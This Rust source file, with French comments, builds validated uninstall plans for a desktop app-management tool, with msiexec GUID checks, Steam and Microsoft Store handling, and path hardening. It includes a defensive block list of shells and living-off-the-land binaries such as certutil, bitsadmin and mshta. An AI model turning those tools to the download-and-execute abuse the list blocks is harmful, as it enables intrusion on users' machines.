//! Architecture d'exécution zéro-confiance (Audit SEC-01) :
//! - résolution stricte par `ItemId` depuis l'état autoritaire Rust (jamais de chemin/commande libre IPC) ;
//! - parsing Windows natif via `CommandLineToArgvW` + défense contre les *Unquoted Uninstall Paths* ;
//! - interdiction absolue des shells (`cmd`, `powershell`, `wscript`, `mshta`, etc.) et scripts ;
//! - validation stricte de `msiexec.exe` (`/I{GUID}` ou `/X{GUID}`) ;
//! - prévention du *DLL Search Order Hijacking* via `current_dir` fixé sur le dossier système
//!   (résolu par `GetSystemDirectoryW`) ou le dossier canonique vérifié ;
//! - règle positive : aucun binaire de `%SystemRoot%` hormis `msiexec.exe` ;
//! - plan lié à son élément par un jeton exigé à l'exécution (MOK-27) ;
//! - lancement par `ShellExecuteExW` pour laisser Windows demander l'élévation (UAC).

use std::fs;
use std::path::{Path, PathBuf};
#[cfg(any(windows, target_os = "macos"))]
use std::process::Command;
use std::sync::OnceLock;

use serde::Serialize;

use crate::fs_guard::should_skip_entry_metadata;
use crate::models::{InstalledItem, ItemSource, normalize_path};
use crate::scanners::ms_store::{
    APPX_UNINSTALL_PREFIX, is_protected_appx_package, is_valid_appx_package_full_name,
    parse_package_full_name,
};
use crate::security_updates::SignatureStatus;

/// Valeurs par défaut, utilisées seulement si l'API Windows ne répond pas (et hors Windows).
const DEFAULT_WINDOWS_DIR: &str = "C:\\Windows";
const DEFAULT_SYSTEM_DIR: &str = "C:\\Windows\\System32";

#[cfg(windows)]
fn read_windows_path(fetch: unsafe extern "system" fn(*mut u16, u32) -> u32) -> Option<String> {
    let mut buf = [0u16; 512];
    // SAFETY: le tampon et sa taille sont valides ; la fonction écrit au plus `buf.len()` unités.
    let len = unsafe { fetch(buf.as_mut_ptr(), buf.len() as u32) } as usize;
    (len > 0 && len < buf.len()).then(|| String::from_utf16_lossy(&buf[..len]))
}

/// Dossier Windows réel (`GetWindowsDirectoryW`), même si Windows n'est pas sur `C:`.
pub(crate) fn windows_dir() -> &'static str {
    static DIR: OnceLock<String> = OnceLock::new();
    DIR.get_or_init(|| {
        #[cfg(windows)]
        {
            use windows_sys::Win32::System::SystemInformation::GetWindowsDirectoryW;
            if let Some(dir) = read_windows_path(GetWindowsDirectoryW) {
                return dir;
            }
        }
        DEFAULT_WINDOWS_DIR.to_string()
    })
}

/// Dossier système réel (`GetSystemDirectoryW`, en général `…\System32`).
pub(crate) fn system_dir() -> &'static str {
    static DIR: OnceLock<String> = OnceLock::new();
    DIR.get_or_init(|| {
        #[cfg(windows)]
        {
            use windows_sys::Win32::System::SystemInformation::GetSystemDirectoryW;
            if let Some(dir) = read_windows_path(GetSystemDirectoryW) {
                return dir;
            }
        }
        DEFAULT_SYSTEM_DIR.to_string()
    })
}

fn msiexec_canonical() -> String {
    format!("{}\\msiexec.exe", system_dir())
}

/// Vrai si `path` est `dir` lui-même ou se trouve dessous (comparaison sans casse).
fn is_under_dir(path: &str, dir: &str) -> bool {
    let path = path.replace('/', "\\").to_ascii_lowercase();
    let dir = dir
        .trim_end_matches(['\\', '/'])
        .replace('/', "\\")
        .to_ascii_lowercase();
    path == dir
        || path
            .strip_prefix(&dir)
            .is_some_and(|rest| rest.starts_with('\\'))
}

/// Noms de shells et LOLBins refusés où qu'ils se trouvent. Ce n'est qu'une défense
/// d'appoint : la règle principale refuse tout binaire situé sous `%SystemRoot%`.
const FORBIDDEN_EXECUTABLES: &[&str] = &[
    "cmd",
    "cmd.exe",
    "powershell",
    "powershell.exe",
    "pwsh",
    "pwsh.exe",
    "wscript",
    "wscript.exe",
    "cscript",
    "cscript.exe",
    "mshta",
    "mshta.exe",
    "rundll32",
    "rundll32.exe",
    "regsvr32",
    "regsvr32.exe",
    "certutil",
    "certutil.exe",
    "bitsadmin",
    "bitsadmin.exe",
    "bash",
    "bash.exe",
    "wsl",
    "wsl.exe",
    "conhost",
    "conhost.exe",
    "forfiles",
    "forfiles.exe",
    "pcalua",
    "pcalua.exe",
    "schtasks",
    "schtasks.exe",
    "sc",
    "sc.exe",
];

/// Façon dont un élément est désinstallé. `trash` (mise à la Corbeille d'une application
/// macOS) et `brew` (Homebrew) sont réservés au portage macOS.
#[derive(Debug, Clone, Copy, Serialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum UninstallMethod {
    Msiexec,
    SteamUri,
    Executable,
    Appx,
    Trash,
    Brew,
}

/// Plan de désinstallation validé, exposé au frontend pour confirmation explicite
/// (binaire et arguments séparés).
#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct UninstallPlan {
    pub executable: String,
    pub args: Vec<String>,
    pub working_dir: String,
    pub method: UninstallMethod,
    /// Conservés le temps de la transition vers `method`.
    pub is_msiexec: bool,
    pub is_steam_uri: bool,
    /// Empreinte de l'élément et de la commande : exigée à l'exécution pour que la commande
    /// lancée soit exactement celle que l'utilisateur a lue.
    pub token: String,
    /// Signature Authenticode du désinstalleur (`None` pour `msiexec`, binaire de Windows).
    pub signature_status: Option<SignatureStatus>,
    pub signer: Option<String>,
    /// Points d'attention affichés dans la confirmation (non signé, dossier inscriptible…).
    pub warnings: Vec<String>,
}

/// Empreinte FNV-1a 64 bits de l'élément et de la commande. Elle ne sert pas à authentifier
/// (la commande est de toute façon reconstruite côté Rust) mais à détecter tout écart entre
/// le plan affiché et le plan exécuté.
pub fn plan_token(item_id: &str, executable: &str, args: &[String], working_dir: &str) -> String {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    let mut feed = |part: &str| {
        for byte in part.bytes().chain(std::iter::once(0x1f)) {
            hash ^= u64::from(byte);
            hash = hash.wrapping_mul(0x0100_0000_01b3);
        }
    };
    feed(item_id);
    feed(executable);
    for arg in args {
        feed(arg);
    }
    feed(working_dir);
    format!("{hash:016x}")
}

/// Refuse l'exécution si le plan reconstruit ne correspond plus à celui que l'utilisateur a confirmé.
pub fn check_plan_token(plan: &UninstallPlan, confirmed_token: &str) -> Result<(), String> {
    if plan.token == confirmed_token {
        Ok(())
    } else {
        Err("La commande de désinstallation a changé depuis la confirmation : relancez l'inspection.".to_string())
    }
}

impl UninstallPlan {
    fn new(
        item: &InstalledItem,
        executable: String,
        args: Vec<String>,
        working_dir: String,
        is_msiexec: bool,
        is_steam_uri: bool,
    ) -> Self {
        let token = plan_token(&item.id, &executable, &args, &working_dir);
        let method = if is_msiexec {
            UninstallMethod::Msiexec
        } else if is_steam_uri {
            UninstallMethod::SteamUri
        } else {
            UninstallMethod::Executable
        };
        Self {
            executable,
            args,
            working_dir,
            method,
            is_msiexec,
            is_steam_uri,
            token,
            signature_status: None,
            signer: None,
            warnings: Vec::new(),
        }
    }

    fn new_appx(item: &InstalledItem, package_full_name: String) -> Self {
        let executable = "Windows.Management.Deployment.PackageManager".to_string();
        let args = vec![package_full_name];
        let working_dir = system_dir().to_string();
        let token = plan_token(&item.id, &executable, &args, &working_dir);
        Self {
            executable,
            args,
            working_dir,
            method: UninstallMethod::Appx,
            is_msiexec: false,
            is_steam_uri: false,
            token,
            signature_status: None,
            signer: None,
            warnings: Vec::new(),
        }
    }
}

#[cfg(target_os = "macos")]
impl UninstallPlan {
    /// Plan macOS : mise à la Corbeille ou Homebrew (MOK-52).
    pub(crate) fn new_mac(
        item: &InstalledItem,
        method: UninstallMethod,
        executable: String,
        args: Vec<String>,
        warnings: Vec<String>,
    ) -> Self {
        let working_dir = "/".to_string();
        let token = plan_token(&item.id, &executable, &args, &working_dir);
        Self {
            executable,
            args,
            working_dir,
            method,
            is_msiexec: false,
            is_steam_uri: false,
            token,
            signature_status: None,
            signer: None,
            warnings,
        }
    }
}

/// Dossiers où n'importe quel programme de l'utilisateur peut écrire : un désinstalleur
/// qui s'y trouve a pu être remplacé sans élévation.
fn is_in_user_writable_dir(path: &str) -> bool {
    ["USERPROFILE", "LOCALAPPDATA", "APPDATA", "TEMP", "TMP"]
        .iter()
        .filter_map(|var| std::env::var(var).ok())
        .filter(|dir| dir.len() > 3)
        .any(|dir| is_under_dir(path, &dir))
}

#[cfg(windows)]
fn signature_of(path: &str) -> (SignatureStatus, Option<String>) {
    let signature = crate::security_updates::verify_file_authenticode(Path::new(path), false);
    (signature.status, signature.signer)
}

#[cfg(not(windows))]
fn signature_of(_path: &str) -> (SignatureStatus, Option<String>) {
    (SignatureStatus::Unavailable, None)
}

/// Complète le plan d'un désinstalleur `.exe` avec sa signature et les avertissements.
fn annotate_plan(mut plan: UninstallPlan, check_signature: bool) -> UninstallPlan {
    if check_signature {
        let (status, signer) = signature_of(&plan.executable);
        match status {
            SignatureStatus::Unsigned => plan.warnings.push(
                "Le désinstalleur n'est pas signé : son éditeur ne peut pas être vérifié."
                    .to_string(),
            ),
            SignatureStatus::Invalid => plan
                .warnings
                .push("La signature du désinstalleur est invalide ou non approuvée.".to_string()),
            SignatureStatus::Valid | SignatureStatus::Unavailable => {}
        }
        plan.signature_status = Some(status);
        plan.signer = signer;
    }
    if is_in_user_writable_dir(&plan.executable) {
        plan.warnings.push("Le désinstalleur se trouve dans un dossier de votre profil, où n'importe quel programme peut écrire.".to_string());
    }
    plan
}

/// Retire le préfixe `\\?\` ajouté par `fs::canonicalize` sur Windows.
fn strip_verbatim_prefix(path: &Path) -> Option<String> {
    let raw = path.to_str()?;
    let stripped = raw.strip_prefix("\\\\?\\").unwrap_or(raw);
    if stripped.to_ascii_lowercase().starts_with("unc\\") {
        return None;
    }
    Some(stripped.to_string())
}

/// Valide un GUID Windows `{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}` (38 caractères).
pub fn is_valid_msi_guid(value: &str) -> bool {
    let bytes = value.as_bytes();
    if bytes.len() != 38 || bytes[0] != b'{' || bytes[37] != b'}' {
        return false;
    }
    for (idx, &b) in bytes.iter().enumerate() {
        match idx {
            0 | 37 => {}
            9 | 14 | 19 | 24 => {
                if b != b'-' {
                    return false;
                }
            }
            _ => {
                if !b.is_ascii_hexdigit() {
                    return false;
                }
            }
        }
    }
    true
}

/// Parse une ligne de commande Windows en arguments via `CommandLineToArgvW`.
#[cfg(windows)]
pub fn parse_windows_command_line(cmd_line: &str) -> Result<Vec<String>, String> {
    use std::ffi::OsStr;
    use std::os::windows::ffi::OsStrExt;
    use windows_sys::Win32::Foundation::LocalFree;
    use windows_sys::Win32::UI::Shell::CommandLineToArgvW;

    let trimmed = cmd_line.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let wide: Vec<u16> = OsStr::new(trimmed)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();
    let mut argc: i32 = 0;

    // SAFETY: `wide` est une chaîne UTF-16 terminée par NUL et `argc` est un pointeur valide.
    let argv = unsafe { CommandLineToArgvW(wide.as_ptr(), &mut argc) };
    if argv.is_null() || argc <= 0 {
        return Err("Impossible d'analyser la commande via CommandLineToArgvW.".to_string());
    }

    let mut result = Vec::with_capacity(argc as usize);
    for i in 0..(argc as usize) {
        // SAFETY: `argv` contient `argc` pointeurs vers des chaînes UTF-16 terminées par NUL.
        let arg_ptr = unsafe { *argv.add(i) };
        if arg_ptr.is_null() {
            continue;
        }
        let mut len = 0usize;
        // SAFETY: la chaîne se termine par un caractère NUL (garanti par Win32).
        while unsafe { *arg_ptr.add(len) } != 0 {
            len += 1;
        }
        // SAFETY: `arg_ptr` est valide sur `len` éléments `u16`.
        let slice = unsafe { std::slice::from_raw_parts(arg_ptr, len) };
        result.push(String::from_utf16_lossy(slice));
    }

    // SAFETY: `argv` a été alloué par `CommandLineToArgvW` et doit être libéré par `LocalFree`.
    unsafe {
        LocalFree(argv.cast());
    }

    if result.is_empty() {
        return Err("Aucun exécutable détecté dans la commande.".to_string());
    }
    Ok(result)
}

#[cfg(not(windows))]
pub fn parse_windows_command_line(cmd_line: &str) -> Result<Vec<String>, String> {
    let trimmed = cmd_line.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let mut args = Vec::new();
    let mut current = String::new();
    let mut in_quotes = false;

    for c in trimmed.chars() {
        match c {
            '"' => in_quotes = !in_quotes,
            ' ' | '\t' if !in_quotes => {
                if !current.is_empty() {
                    args.push(std::mem::take(&mut current));
                }
            }
            _ => current.push(c),
        }
    }
    if !current.is_empty() {
        args.push(current);
    }

    if args.is_empty() {
        Err("Aucun exécutable détecté dans la commande.".to_string())
    } else {
        Ok(args)
    }
}

/// Défense contre les *Unquoted Uninstall Paths* :
/// si la chaîne brute ne commence pas par `"` mais commence par un chemin Windows avec espaces
/// se terminant par `.exe` (ex: `C:\Program Files\App\unins000.exe /SILENT`),
/// extrait explicitement le chemin complet jusqu'à `.exe` puis parse le reste via `CommandLineToArgvW`.
fn split_executable_and_args(raw_cmd: &str) -> Result<(String, Vec<String>), String> {
    let trimmed = raw_cmd.trim();
    if trimmed.is_empty() {
        return Err("Commande de désinstallation vide.".to_string());
    }

    let bytes = trimmed.as_bytes();
    let starts_with_unquoted_drive = !trimmed.starts_with('"')
        && bytes.len() >= 3
        && bytes[0].is_ascii_alphabetic()
        && bytes[1] == b':';

    if starts_with_unquoted_drive {
        let lower = trimmed.to_ascii_lowercase();
        if let Some(exe_idx) = lower.find(".exe") {
            let exe_end = exe_idx + 4;
            let boundary_ok = matches!(
                trimmed[exe_end..].chars().next(),
                None | Some(' ') | Some('\t')
            );
            if boundary_ok {
                let exe = trimmed[..exe_end].trim().to_string();
                let rest = trimmed[exe_end..].trim();
                let args = if rest.is_empty() {
                    Vec::new()
                } else {
                    // Préfixe factice pour réutiliser CommandLineToArgvW uniquement sur les arguments
                    let mut parsed = parse_windows_command_line(&format!("stub.exe {rest}"))?;
                    if !parsed.is_empty() {
                        parsed.remove(0);
                    }
                    parsed
                };
                return Ok((exe, args));
            }
        }
    }

    let mut argv = parse_windows_command_line(trimmed)?;
    let exe = argv.remove(0);
    Ok((exe, argv))
}

fn is_forbidden_executable(exe_raw: &str) -> bool {
    let file_name = Path::new(exe_raw)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or(exe_raw)
        .to_ascii_lowercase();

    FORBIDDEN_EXECUTABLES.contains(&file_name.as_str())
}

fn is_msiexec_name(exe_raw: &str) -> bool {
    let lower = exe_raw.trim().replace('/', "\\").to_ascii_lowercase();
    lower == "msiexec"
        || lower == "msiexec.exe"
        || lower == msiexec_canonical().to_ascii_lowercase()
        || lower == format!("{}\\syswow64\\msiexec.exe", windows_dir()).to_ascii_lowercase()
}

/// Valide strictement les arguments `msiexec.exe` : uniquement `/X{GUID}` ou `/I{GUID}`
/// (éventuellement séparés `/X {GUID}` + options UI sûres sans propriété ni MSI externe).
fn validate_msiexec_args(raw_args: &[String]) -> Result<Vec<String>, String> {
    let mut normalized_args: Vec<String> = Vec::new();
    let mut found_guid_action = false;
    let mut i = 0;

    while i < raw_args.len() {
        let arg = raw_args[i].trim();
        let upper = arg.to_ascii_uppercase();

        if let Some(guid) = upper
            .strip_prefix("/X")
            .or_else(|| upper.strip_prefix("-X"))
            .or_else(|| upper.strip_prefix("/I"))
            .or_else(|| upper.strip_prefix("-I"))
        {
            let flag = if upper.starts_with("/X") || upper.starts_with("-X") {
                "/X"
            } else {
                "/I"
            };

            let target_guid = if guid.is_empty() {
                i += 1;
                raw_args
                    .get(i)
                    .map(|s| s.trim())
                    .ok_or_else(|| "GUID produit manquant après /X ou /I.".to_string())?
            } else {
                &arg[2..]
            };

            if !is_valid_msi_guid(target_guid) {
                return Err(format!(
                    "Argument msiexec refusé (GUID produit invalide ou MSI externe interdit) : {target_guid}"
                ));
            }
            if found_guid_action {
                return Err(
                    "Plusieurs actions msiexec dans la même commande sont interdites.".to_string(),
                );
            }

            found_guid_action = true;
            normalized_args.push(format!("{flag}{target_guid}"));
        } else if matches!(
            upper.as_str(),
            "/PASSIVE" | "/QB" | "/QF" | "/QN" | "/NORESTART" | "/PROMPTREBOOT"
        ) {
            normalized_args.push(arg.to_string());
        } else {
            return Err(format!(
                "Argument msiexec non autorisé par la politique zéro-confiance : {arg}"
            ));
        }

        i += 1;
    }

    if !found_guid_action {
        return Err("Commande msiexec invalide : /X{GUID} ou /I{GUID} requis.".to_string());
    }

    Ok(normalized_args)
}

/// Détecte le chemin de `steam.exe` depuis le Registre Windows (uniquement pour les URI `steam://uninstall/<id>`).
#[cfg(windows)]
fn resolve_steam_executable() -> Option<PathBuf> {
    use winreg::RegKey;
    use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE, KEY_READ};

    if let Ok(key) =
        RegKey::predef(HKEY_CURRENT_USER).open_subkey_with_flags("Software\\Valve\\Steam", KEY_READ)
        && let Ok(exe) = key.get_value::<String, _>("SteamExe")
        && let Some(norm) = normalize_path(&exe)
    {
        let p = PathBuf::from(norm);
        if p.is_file() {
            return Some(p);
        }
    }

    for subkey in [
        "SOFTWARE\\WOW6432Node\\Valve\\Steam",
        "SOFTWARE\\Valve\\Steam",
    ] {
        if let Ok(key) = RegKey::predef(HKEY_LOCAL_MACHINE).open_subkey_with_flags(subkey, KEY_READ)
            && let Ok(dir) = key.get_value::<String, _>("InstallPath")
            && let Some(norm) = normalize_path(&dir)
        {
            let p = PathBuf::from(norm).join("steam.exe");
            if p.is_file() {
                return Some(p);
            }
        }
    }

    let fallback = PathBuf::from("C:\\Program Files (x86)\\Steam\\steam.exe");
    fallback.is_file().then_some(fallback)
}

#[cfg(not(windows))]
fn resolve_steam_executable() -> Option<PathBuf> {
    None
}

#[cfg(windows)]
fn appx_package_exists_in_registry(package_full_name: &str) -> bool {
    use winreg::RegKey;
    use winreg::enums::{HKEY_CURRENT_USER, KEY_READ};

    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let path = format!(
        "Software\\Classes\\Local Settings\\Software\\Microsoft\\Windows\\CurrentVersion\\AppModel\\Repository\\Packages\\{package_full_name}"
    );
    hkcu.open_subkey_with_flags(&path, KEY_READ).is_ok()
}

#[cfg(not(windows))]
fn appx_package_exists_in_registry(_package_full_name: &str) -> bool {
    false
}

/// Analyse et valide la `UninstallString` d'un `InstalledItem` selon la politique zéro-confiance.
/// `verify_fs` permet de désactiver la vérification d'existence sur disque dans les tests unitaires
/// sur chemins fictifs, tout en restant strictement `true` en production.
pub fn build_uninstall_plan(
    item: &InstalledItem,
    verify_fs: bool,
) -> Result<UninstallPlan, String> {
    #[cfg(target_os = "macos")]
    if matches!(
        item.source,
        ItemSource::MacApp | ItemSource::MacAppStore | ItemSource::HomebrewCask
    ) || (item.source == ItemSource::Launcher
        && item
            .uninstall_string
            .as_deref()
            .is_some_and(|raw| raw.starts_with(crate::mac_uninstall::TRASH_UNINSTALL_PREFIX)))
    {
        return crate::mac_uninstall::build_plan(item);
    }

    let raw = item
        .uninstall_string
        .as_deref()
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| "Ce programme ne dispose pas de commande de désinstallation.".to_string())?;

    // Cas 0 : paquet Microsoft Store (AppX/MSIX) désinstallé via l'API native WinRT PackageManager
    if let Some(full_name) = raw.strip_prefix(APPX_UNINSTALL_PREFIX) {
        let full_name = full_name.trim();
        if item.source != ItemSource::MsStore {
            return Err(
                "Incohérence : la désinstallation AppX est réservée aux applications Microsoft Store."
                    .to_string(),
            );
        }
        if !is_valid_appx_package_full_name(full_name) {
            return Err(
                "Identifiant de paquet Microsoft Store (PackageFullName) invalide.".to_string(),
            );
        }
        let (pkg_name, _) = parse_package_full_name(full_name)
            .ok_or_else(|| "Impossible de lire le nom du paquet Microsoft Store.".to_string())?;
        let pkg_name_lower = pkg_name.to_ascii_lowercase();
        if item.id != format!("msstore:{pkg_name_lower}") {
            return Err(
                "Incohérence entre le PackageFullName et l'identifiant de l'application Microsoft Store."
                    .to_string(),
            );
        }
        if is_protected_appx_package(&pkg_name_lower) {
            return Err(
                "Désinstallation refusée : ce paquet Microsoft Store est protégé ou requis par Windows."
                    .to_string(),
            );
        }
        if verify_fs && !appx_package_exists_in_registry(full_name) {
            return Err(
                "Ce paquet Microsoft Store ne semble plus installé pour votre compte Windows."
                    .to_string(),
            );
        }
        return Ok(UninstallPlan::new_appx(item, full_name.to_string()));
    }

    // Cas 1 : URI Steam stricte `steam://uninstall/<app_id>`
    if let Some(id_str) = raw.strip_prefix("steam://uninstall/") {
        let parsed_id: u32 = id_str
            .trim()
            .parse()
            .map_err(|_| "URI Steam de désinstallation invalide.".to_string())?;
        if item.steam_app_id != Some(parsed_id) {
            return Err(
                "Incohérence entre l'URI Steam et le Steam AppID de l'élément.".to_string(),
            );
        }

        #[cfg(target_os = "macos")]
        if verify_fs {
            return crate::mac_uninstall::build_steam_plan(item, parsed_id);
        }

        let steam_exe = if verify_fs {
            let p = resolve_steam_executable()
                .ok_or_else(|| "Client Steam introuvable sur cette machine.".to_string())?;
            let canonical = fs::canonicalize(&p)
                .map_err(|_| "Impossible de canoniser le chemin de steam.exe.".to_string())?;
            strip_verbatim_prefix(&canonical)
                .ok_or_else(|| "Chemin Steam non local refusé.".to_string())?
        } else {
            "C:\\Program Files (x86)\\Steam\\steam.exe".to_string()
        };

        let plan = UninstallPlan::new(
            item,
            steam_exe,
            vec![format!("steam://uninstall/{parsed_id}")],
            system_dir().to_string(),
            false,
            true,
        );
        return Ok(annotate_plan(plan, verify_fs));
    }

    let (exe_raw, args) = split_executable_and_args(raw)?;

    // Rejeter immédiatement tout shell / LOLBin
    if is_forbidden_executable(&exe_raw) {
        return Err(format!(
            "Exécution bloquée : l'interpréteur ou outil système `{exe_raw}` est interdit pour la désinstallation."
        ));
    }

    // Cas 2 : msiexec.exe -> validation stricte /X{GUID} ou /I{GUID} + binaire System32 fixe
    if is_msiexec_name(&exe_raw) {
        let validated_args = validate_msiexec_args(&args)?;
        return Ok(UninstallPlan::new(
            item,
            msiexec_canonical(),
            validated_args,
            system_dir().to_string(),
            true,
            false,
        ));
    }

    // Cas 3 : désinstalleur .exe dédié
    let exe_norm =
        normalize_path(&exe_raw).ok_or_else(|| "Chemin d'exécutable invalide.".to_string())?;

    if exe_norm.starts_with("\\\\") || exe_norm.split('\\').any(|seg| seg == "..") {
        return Err("Les chemins UNC réseau et traversées `..` sont interdits.".to_string());
    }

    // Doit être un chemin absolu avec lettre de lecteur (ex. C:\...) et extension .exe stricte
    let bytes = exe_norm.as_bytes();
    let is_abs_drive = bytes.len() >= 3 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':';
    if !is_abs_drive {
        return Err(format!(
            "Exécutable relatif refusé (chemin absolu .exe requis) : {exe_norm}"
        ));
    }

    let is_exe_ext = Path::new(&exe_norm)
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("exe"));
    if !is_exe_ext {
        return Err(format!(
            "Extension non autorisée : seul un binaire `.exe` direct est autorisé ({exe_norm})."
        ));
    }

    // Cas particulier : `"...\steam.exe" steam://uninstall/<id>` issu du Registre
    let is_steam_uri = Path::new(&exe_norm)
        .file_name()
        .and_then(|n| n.to_str())
        .is_some_and(|n| n.eq_ignore_ascii_case("steam.exe"))
        && args.len() == 1
        && args[0]
            .to_ascii_lowercase()
            .starts_with("steam://uninstall/");

    let (final_exe, working_dir) = if verify_fs {
        let exe_path = Path::new(&exe_norm);
        let meta = fs::symlink_metadata(exe_path).map_err(|_| {
            "Le binaire de désinstallation est introuvable sur le disque.".to_string()
        })?;
        if !meta.is_file() || should_skip_entry_metadata(&meta) {
            return Err(
                "Le binaire de désinstallation doit être un fichier réel (hors lien symbolique / Cloud)."
                    .to_string(),
            );
        }

        let canonical = fs::canonicalize(exe_path)
            .map_err(|_| "Impossible de résoudre le chemin canonique du binaire.".to_string())?;
        let canonical_str = strip_verbatim_prefix(&canonical)
            .ok_or_else(|| "Le binaire canonique pointe hors d'un disque local.".to_string())?;

        // Anti-DLL Search Order Hijacking : fixer current_dir sur System32 pour les binaires système/Steam,
        // sinon sur le dossier parent canonique vérifié de l'exécutable.
        let cwd = if is_steam_uri {
            system_dir().to_string()
        } else {
            canonical
                .parent()
                .and_then(strip_verbatim_prefix)
                .unwrap_or_else(|| system_dir().to_string())
        };
        (canonical_str, cwd)
    } else {
        let cwd = if is_steam_uri {
            system_dir().to_string()
        } else {
            Path::new(&exe_norm)
                .parent()
                .and_then(|p| p.to_str())
                .map(ToString::to_string)
                .unwrap_or_else(|| system_dir().to_string())
        };
        (exe_norm, cwd)
    };

    // Règle positive : hormis `msiexec.exe` (traité plus haut), aucun binaire de Windows
    // (`reg.exe`, `shutdown.exe`, copie renommée de `cmd.exe`…) ne peut servir de désinstalleur.
    if is_under_dir(&final_exe, windows_dir()) {
        return Err(format!(
            "Exécution bloquée : `{final_exe}` est un programme de Windows, pas un désinstalleur."
        ));
    }

    let plan = UninstallPlan::new(item, final_exe, args, working_dir, false, is_steam_uri);
    Ok(annotate_plan(plan, verify_fs))
}

/// Ouvre le répertoire d'installation d'un `InstalledItem` via `C:\Windows\explorer.exe`
/// sans passer par `opener:default` ni par aucun shell.
#[cfg(windows)]
pub fn open_item_directory(item: &InstalledItem) -> Result<(), String> {
    let raw_loc = item
        .install_location
        .as_deref()
        .ok_or_else(|| "Aucun dossier d'installation connu pour cet élément.".to_string())?;

    let norm =
        normalize_path(raw_loc).ok_or_else(|| "Chemin d'installation invalide.".to_string())?;
    if norm.starts_with("\\\\") || norm.split('\\').any(|seg| seg == "..") {
        return Err("Ouverture refusée : chemin réseau UNC ou traversée détectée.".to_string());
    }

    let path = Path::new(&norm);
    let meta = fs::symlink_metadata(path)
        .map_err(|_| "Le dossier d'installation n'existe plus sur le disque.".to_string())?;
    if !meta.is_dir() || should_skip_entry_metadata(&meta) {
        return Err("Le chemin ne pointe pas vers un dossier local réel.".to_string());
    }

    let canonical = fs::canonicalize(path)
        .map_err(|_| "Impossible de résoudre le chemin canonique du dossier.".to_string())?;
    let canonical_str = strip_verbatim_prefix(&canonical)
        .ok_or_else(|| "Ouverture refusée hors disque local.".to_string())?;

    Command::new(format!("{}\\explorer.exe", windows_dir()))
        .arg(&canonical_str)
        .current_dir(system_dir())
        .spawn()
        .map_err(|e| format!("Impossible d'ouvrir l'Explorateur Windows : {e}"))?;

    Ok(())
}

/// Révèle un chemin local validé dans le Finder (`/usr/bin/open -R`), sans shell (MOK-58).
///
/// Le chemin est canonicalisé (liens symboliques résolus, plus aucun `..`) puis revérifié
/// contre les garde-fous : une racine système ne peut jamais être visée.
#[cfg(target_os = "macos")]
pub fn reveal_in_finder(path: &Path) -> Result<(), String> {
    use crate::fs_guard::is_safe_scannable_dir;

    let canonical = fs::canonicalize(path)
        .map_err(|_| "Impossible de résoudre le chemin canonique du dossier.".to_string())?;
    let canonical_str = canonical
        .to_str()
        .ok_or_else(|| "Chemin canonique non UTF-8.".to_string())?;
    if !canonical_str.starts_with('/') || !is_safe_scannable_dir(canonical_str) {
        return Err("Ouverture refusée : dossier système ou racine partagée.".to_string());
    }
    Command::new("/usr/bin/open")
        .arg("-R")
        .arg(&canonical)
        .current_dir("/")
        .spawn()
        .map_err(|e| format!("Impossible d'ouvrir le Finder : {e}"))?;
    Ok(())
}

/// Révèle le dossier d'installation (ou le bundle `.app`) d'un élément dans le Finder.
#[cfg(target_os = "macos")]
pub fn open_item_directory(item: &InstalledItem) -> Result<(), String> {
    use crate::fs_guard::is_safe_scannable_dir;

    let raw_loc = item
        .install_location
        .as_deref()
        .ok_or_else(|| "Aucun dossier d'installation connu pour cet élément.".to_string())?;
    let norm =
        normalize_path(raw_loc).ok_or_else(|| "Chemin d'installation invalide.".to_string())?;
    if !norm.starts_with('/') || !is_safe_scannable_dir(&norm) {
        return Err("Ouverture refusée : dossier système ou racine partagée.".to_string());
    }
    let path = Path::new(&norm);
    let meta = fs::symlink_metadata(path)
        .map_err(|_| "Le dossier d'installation n'existe plus sur le disque.".to_string())?;
    if !meta.is_dir() || should_skip_entry_metadata(&meta) {
        return Err("Le chemin ne pointe pas vers un dossier local réel.".to_string());
    }
    reveal_in_finder(path)
}

#[cfg(not(any(windows, target_os = "macos")))]
pub fn open_item_directory(_item: &InstalledItem) -> Result<(), String> {
    Err("L'ouverture du dossier n'est pas prise en charge sur ce système.".to_string())
}

/// Détermine si un désinstalleur qui a quitté rapidement (< 3 s) mérite une surveillance
/// post-sortie (cas classique des désinstalleurs NSIS / Inno Setup qui se copient dans `%TEMP%`
/// et rendent immédiatement la main au processus appelant).
pub fn should_watch_post_exit_cleanup(plan: &UninstallPlan, elapsed_ms: u128) -> bool {
    !plan.is_steam_uri
        && !plan.is_msiexec
        && !matches!(
            plan.method,
            UninstallMethod::Appx | UninstallMethod::Trash | UninstallMethod::Brew
        )
        && elapsed_ms < 3_000
}

/// Met un argument entre guillemets selon les règles de `CommandLineToArgvW`, pour que le
/// programme lancé retrouve exactement la liste d'arguments validée.
pub fn quote_windows_arg(arg: &str) -> String {
    if !arg.is_empty() && !arg.contains([' ', '\t', '\n', '\x0b', '"']) {
        return arg.to_string();
    }
    let mut out = String::with_capacity(arg.len() + 2);
    out.push('"');
    let mut backslashes = 0usize;
    for c in arg.chars() {
        match c {
            '\\' => backslashes += 1,
            '"' => {
                out.extend(std::iter::repeat_n('\\', backslashes * 2 + 1));
                out.push('"');
                backslashes = 0;
            }
            _ => {
                out.extend(std::iter::repeat_n('\\', backslashes));
                out.push(c);
                backslashes = 0;
            }
        }
    }
    out.extend(std::iter::repeat_n('\\', backslashes * 2));
    out.push('"');
    out
}

/// Désinstalleur lancé, dont on peut attendre la fin.
pub enum RunningUninstaller {
    #[cfg(windows)]
    Process(windows_sys::Win32::Foundation::HANDLE),
    #[cfg_attr(not(windows), allow(dead_code))]
    Completed(Option<i32>),
}

// SAFETY: un handle de processus Windows peut être utilisé depuis n'importe quel thread.
